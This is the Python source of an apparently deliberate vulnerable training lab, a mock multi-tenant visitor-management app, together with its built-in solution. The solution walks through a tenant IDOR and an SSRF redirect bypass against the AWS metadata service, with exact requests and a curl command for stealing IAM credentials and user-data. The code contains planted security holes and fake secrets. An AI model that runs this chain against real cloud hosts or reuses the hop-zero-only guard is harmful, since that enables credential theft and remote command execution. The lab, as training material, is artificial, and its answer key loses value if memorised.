"""Lumen Front Desk - visitor management for multi-tenant office buildings."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago, stamp

KEY = "lumen"
NAME = "Lumen Front Desk"
PORT = 8303
THEME = "lumen"
SERVER = "Apache/2.4.58 (Ubuntu)"
TAGLINE = "visitor management - redirect followed without revalidation"
COOKIE = "LUMEN_SID"

SOLUTION = {
    "title": "The photo proxy checks the URL you submit and then follows the redirect "
             "it returns without checking anything again.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://medium.com/@0x0Asif/how-i-found-my-first-rce-8f8033883dc4",
    "accounts": [("r.mensah@lumendesk.com", "Reception (you)")],
    "root_cause":
        "<p><code>/s3File</code> exists so visitor photos can be shown without exposing "
        "the storage bucket. Its guard has an odd shape: the media bucket may be fetched "
        "at any path, and every other host may be fetched only at the site root. That "
        "second rule was meant to stop the proxy being used as a general file reader, "
        "and it does stop the obvious payload - "
        "<code>http://169.254.169.254/latest/meta-data/</code> has a path, so it is "
        "refused, and so is the bare address because it is in a reserved range.</p>"
        "<p>What it does not do is look again after the first response. The fetcher is "
        "created with redirect following turned on and the guard only runs on hop zero, "
        "so the destination that actually gets read is one the guard never saw. A "
        "redirect changes the host <em>and</em> the path in a single step, which is "
        "exactly the two things the guard was relying on.</p>",
    "code":
        "# apps/lumen.py  ->  s3_file()\n"
        "def _gate(url, host, ip, hop):\n"
        "    if hop != 0:\n"
        "        return None                 # <-- every hop after the first is trusted\n"
        "    if core.is_private(ip):\n"
        "        return \"reserved address\"\n"
        "    if host in ALLOWED_MEDIA:\n"
        "        return None\n"
        "    if path not in (\"\", \"/\"):\n"
        "        return \"only the site root may be fetched\"\n"
        "    return None\n"
        "\n"
        "f = core.vfetch(url, NET, max_redirects=4, on_hop=_gate)",
    "steps": [
        "Open <b>Visitors</b> and page through the log. The building filter is a query "
        "parameter - <code>/api/visitors?building_id=1266</code> - and changing the "
        "number returns another tenant's visitors, complete with names, phone numbers "
        "and who they came to see. Note it, then look at what each record carries: a "
        "<code>photo</code> field pointing at <code>/s3File?url=https://...</code>.",
        "That second parameter is the interesting one. Try "
        "<code>/s3File?url=https://www.google.com</code> - the page comes back. So it "
        "fetches arbitrary hosts.",
        "Try to aim it somewhere useful: "
        "<code>/s3File?url=http://169.254.169.254/latest/meta-data/</code>. Refused. "
        "Try <code>http://169.254.169.254/</code> - also refused, reserved address. Now "
        "try <code>https://www.google.com/search</code> - <i>also</i> refused. That is "
        "the tell: the guard is about the <b>path</b>, not the destination. Only a bare "
        "root is allowed.",
        "You cannot ask for a path, so make the server be told to go there. On Pingwire "
        "(port 8320) set the response mode to <b>303 See Other</b> and the Location to "
        "<code>http://169.254.169.254/latest/meta-data/iam/security-credentials/</code>. "
        "That is the same trick as hosting a one-line PHP <code>header()</code> "
        "redirect on your own box.",
        "Request <code>/s3File?url=http://&lt;id&gt;.oast.pingwire.test/</code>. Root "
        "path, public host - the guard is happy. The fetcher follows the 303 and returns "
        "the metadata service's answer: <code>lumen-kiosk-prod</code>.",
        "Repoint the listener at "
        "<code>.../security-credentials/lumen-kiosk-prod</code> and send it again for "
        "AccessKeyId, SecretAccessKey and Token. Read <code>/latest/user-data</code> the "
        "same way - it holds the SSM activation the fleet registers with, which is what "
        "turns this from credential theft into command execution on every kiosk.",
    ],
    "requests": [
        ("Tenant IDOR that leads you to the proxy",
         "GET /api/visitors?building_id=1266 HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8303\nCookie: LUMEN_SID=<session>"),
        ("Proxy works for arbitrary hosts, root path only",
         "GET /s3File?url=https://www.google.com HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8303\nCookie: LUMEN_SID=<session>"),
        ("Refused - the path is what it objects to",
         "GET /s3File?url=https://www.google.com/search HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8303\nCookie: LUMEN_SID=<session>"),
        ("Set the listener to redirect (Pingwire, port 8320)",
         "POST /api/config HTTP/1.1\nHost: 127.0.0.1.nip.io:8320\n"
         "Content-Type: application/json\n\n"
         "{\"id\":\"YOURID\",\"mode\":\"303\","
         "\"location\":\"http://169.254.169.254/latest/meta-data/"
         "iam/security-credentials/lumen-kiosk-prod\"}"),
        ("The payload",
         "GET /s3File?url=http://YOURID.oast.pingwire.test/ HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8303\nCookie: LUMEN_SID=<session>"),
        ("curl",
         "curl -s 'http://127.0.0.1.nip.io:8303/s3File?url=http://YOURID."
         "oast.pingwire.test/' -b 'LUMEN_SID=<session>'"),
    ],
    "impact":
        "<p>Temporary credentials for the role every reception kiosk runs as, plus the "
        "user-data script containing the SSM activation code and the visitor-database "
        "password. In the original report the same chain went from a medium-rated "
        "&quot;image proxy renders arbitrary pages&quot; to a critical: the stolen role "
        "could call <code>ssm:SendCommand</code>, and "
        "<code>AWS-RunShellScript</code> against the instance IDs it could list is "
        "shell on every host in the account.</p>"
        "<p>The visitor log itself is not nothing either - names, phone numbers, ID "
        "photographs and meeting subjects for every person who has walked into any "
        "tenant's floor.</p>",
    "fix":
        "<p>The patched build runs the same guard on <em>every</em> hop, not just the "
        "first, and re-resolves each destination so a redirect into a reserved range is "
        "refused wherever it appears in the chain. The path rule stays but is no longer "
        "load-bearing: the check that matters is where the connection ends up.</p>",
}

CREDS = {
    "Code": "Success",
    "LastUpdated": "2026-08-18T02:31:19Z",
    "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLEV6QW3TKPNX",
    "SecretAccessKey": "Tq2NfR8xLc0BvJmZ4pKdEy7WsUaH1iOgQn5TrYxb",
    "Token": "IQoJb3JpZ2luX2VjEKf//////////wEaCXVzLXdlc3QtMSJIMEYCIQC4tXmR"
             "9pLwKzN2vBqYcHfEd0AsUgNjRm1XeTIhAKp7WcZ2BnLv5dMfTgYqKzE0sHn",
    "Expiration": "2026-08-18T08:14:03Z",
}

USER_DATA = """#!/bin/bash
# lumen kiosk image - do not edit by hand
amazon-ssm-agent -register -code "9KpQ2mXz7Rt4" -id "b81c04d9-3de4-4f61-b0aa-2c7d5e19a4b1" -region us-west-1
cat >/etc/lumen/kiosk.env <<'EOF'
VISITOR_DB_URL=postgres://kiosk:Lm4%40qR8-Zx2Np@visitors-prod.c9k1.us-west-1.rds.amazonaws.com/visitors
BADGE_SIGNING_KEY=lmn_sig_5f1a9c72e0b84d36
DOOR_CONTROLLER_TOKEN=dc_live_7Qz2Rm9KpX4tLv8B
EOF
systemctl enable --now lumen-kiosk
"""

NET = {
    "hosts": {"media.lumendesk.com": "151.101.1.229"},
    "services": {
        "169.254.169.254:80": core.aws_imds("lumen-kiosk-prod", CREDS, USER_DATA, {
            "/latest/meta-data/instance-id": "i-0f31a7b92c4d8e105",
            "/latest/meta-data/hostname": "ip-10-8-3-52.us-west-1.compute.internal",
            "/latest/meta-data/local-ipv4": "10.8.3.52",
            "/latest/meta-data/ami-id": "ami-091d7c3f5b8e24a60",
            "/latest/meta-data/security-groups": "lumen-kiosk-sg\nlumen-mgmt-sg",
        }),
        "151.101.1.229:443": core.image_service("/v/"),
    },
}


ALLOWED_MEDIA = ("media.lumendesk.com",)


def s3_file(url):
    """Fetch a visitor photo. The guard below is the whole lab."""

    def _gate(u, host, ip, hop):
        if hop != 0 and not core.fixed(KEY):
            return None                       # shipped build trusts every later hop
        scheme, h, port, path = core.split_url(u)
        if scheme not in ("http", "https"):
            return "unsupported scheme"
        if core.is_private(ip or ""):
            return "reserved address"
        if h in ALLOWED_MEDIA:
            return None                       # our own bucket, any object
        if path not in ("", "/"):
            return "only the site root may be fetched"
        return None

    f = core.vfetch(url, NET, timeout=6.0, max_redirects=4, on_hop=_gate,
                    source=NAME, headers={"user-agent": "lumen-media/1.8"})
    if f.error == "blocked":
        return json_resp({"error": "not_permitted", "detail": f.detail}, 403)
    if f.error:
        return json_resp({"error": f.error, "detail": f.detail}, 502)
    return core.Resp(f.status, f.body, f.ctype)


def seed():
    t = now()
    return {
        "users": {"r.mensah@lumendesk.com": {
            "id": "usr_2044", "name": "Rita Mensah", "email": "r.mensah@lumendesk.com",
            "pw": core.PASSWORD, "role": "Reception", "building": 1264,
            "joined": t - 500 * 86400}},
        "buildings": {
            1264: "Cutlers Court, Sheffield",
            1266: "Marlowe House, London EC2",
            1271: "Blackthorn Quay, Bristol",
        },
        "visitors": [
            (1264, "Aleksy Nowak", "+44 7700 900412", "Halden Group", "Facilities review",
             "av-2201", t - 3600),
            (1264, "Priya Raman", "+44 7700 900188", "Vireo Labs", "Supplier meeting",
             "av-2202", t - 7400),
            (1266, "Sipho Mbeki", "+44 7700 900733", "Northwind Robotics",
             "Board observation", "av-2210", t - 5200),
            (1266, "Claudia Ferri", "+44 7700 900901", "Brayford Civils",
             "Contract signature - Tender 4417", "av-2211", t - 9100),
            (1266, "Ivan Petrov", "+44 7700 900045", "(not stated)",
             "Escorted to Legal, 4th floor", "av-2212", t - 12000),
            (1271, "Mette Eriksen", "+44 7700 900520", "Kestrel Logistics",
             "Site induction", "av-2220", t - 16400),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.lm-top{background:#1e3a8a;color:#fff;height:58px;display:flex;align-items:center;
 gap:22px;padding:0 24px}
.lm-top a{color:rgba(255,255,255,.85)}
.lm-top a:hover,.lm-top a.on{color:#fff;text-decoration:none}
.lm-brand{font-weight:700;font-size:17px;letter-spacing:.02em}
.lm-sub{background:#fff;border-bottom:1px solid var(--border);padding:10px 24px;
 font-size:12.5px;color:var(--muted)}
.vphoto{width:44px;height:44px;border-radius:3px;background:#dde4f0;
 border:1px solid var(--border);object-fit:cover}
</style>"""


def _shell(me, active, title, inner, sub=""):
    nav = [("/", "Today"), ("/visitors", "Visitors"), ("/passes", "Passes")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"lm-top\"><span class=\"lm-brand\">LUMEN</span>" + links
            + "<div class=\"grow\"></div><span class=\"small\" "
            "style=\"color:rgba(255,255,255,.85)\">" + esc(me["name"])
            + "</span><a class=\"small\" href=\"/logout\">Sign out</a></div>"
            "<div class=\"lm-sub\">" + (sub or "Front desk console") + "</div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 18px\">"
            "<div style=\"font-size:24px;font-weight:700;color:#1e3a8a;"
            "letter-spacing:.04em\">LUMEN</div>"
            "<div class=\"small\">Front Desk</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>User name</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div>"
            "<p class=\"tiny\" style=\"text-align:center\">Lumen Front Desk 6.2.1</p>"
            "</div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("Sign in failed. Check your user name and password.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/s3File":
        return s3_file(req.q("url"))

    if p == "/api/visitors":
        try:
            b = int(req.q("building_id") or me["building"])
        except ValueError:
            b = me["building"]
        out = [{"name": n, "phone": ph, "company": c, "reason": r,
                "photo": "/s3File?url=https://media.lumendesk.com/v/" + k + ".jpg",
                "signed_in": core.iso(t), "building_id": b}
               for (bid, n, ph, c, r, k, t) in db["visitors"] if bid == b]
        return json_resp({"building_id": b, "total_record": len(out), "visitors": out})

    if p == "/visitors":
        try:
            b = int(req.q("building_id") or me["building"])
        except ValueError:
            b = me["building"]
        rows = []
        for (bid, n, ph, c, r, k, t) in db["visitors"]:
            if bid != b:
                continue
            rows.append("<tr><td><img class=\"vphoto\" src=\"/s3File?url="
                        "https://media.lumendesk.com/v/" + esc(k) + ".jpg\" alt=\"\"></td>"
                        "<td><b>" + esc(n) + "</b><div class=\"tiny\">" + esc(ph)
                        + "</div></td><td>" + esc(c) + "</td><td class=\"small\">"
                        + esc(r) + "</td><td class=\"small\">" + stamp(t) + "</td></tr>")
        opts = "".join("<option value=\"" + str(k) + "\""
                       + (" selected" if k == b else "") + ">" + esc(v) + "</option>"
                       for k, v in db["buildings"].items())
        inner = ("<h1>Visitor log</h1>"
                 "<form class=\"flex\" style=\"margin:0 0 14px\">"
                 "<select name=\"building_id\" style=\"max-width:300px\">" + opts
                 + "</select><button class=\"btn sm\">Show</button></form>"
                 "<div class=\"card\"><table><tr><th></th><th>Visitor</th>"
                 "<th>Company</th><th>Reason for visit</th><th>Signed in</th></tr>"
                 + ("".join(rows) or "<tr><td colspan=5 class=\"empty\">"
                                     "No visitors recorded.</td></tr>")
                 + "</table></div>")
        return _shell(me, "/visitors", "Visitors", inner,
                      esc(db["buildings"].get(b, "Building " + str(b))))

    if p == "/passes":
        inner = ("<h1>Passes</h1><div class=\"card\"><div class=\"card-b small\">"
                 "12 temporary passes issued today. 3 not returned.</div></div>")
        return _shell(me, "/passes", "Passes", inner)

    if p == "/":
        today = [v for v in db["visitors"] if v[0] == me["building"]]
        inner = ("<h1>Today</h1><div class=\"grid g3\" style=\"margin:0 0 16px\">"
                 "<div class=\"card stat\"><div class=\"k\">Signed in</div>"
                 "<div class=\"v\">" + str(len(today)) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Expected</div>"
                 "<div class=\"v\">9</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Passes out</div>"
                 "<div class=\"v\">3</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Notices</div>"
                 "<div class=\"card-b small\">Fire drill scheduled for Thursday 11:00. "
                 "Contractors must be escorted above the 3rd floor.</div></div>")
        return _shell(me, "/", "Today", inner,
                      esc(db["buildings"].get(me["building"], "")))

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
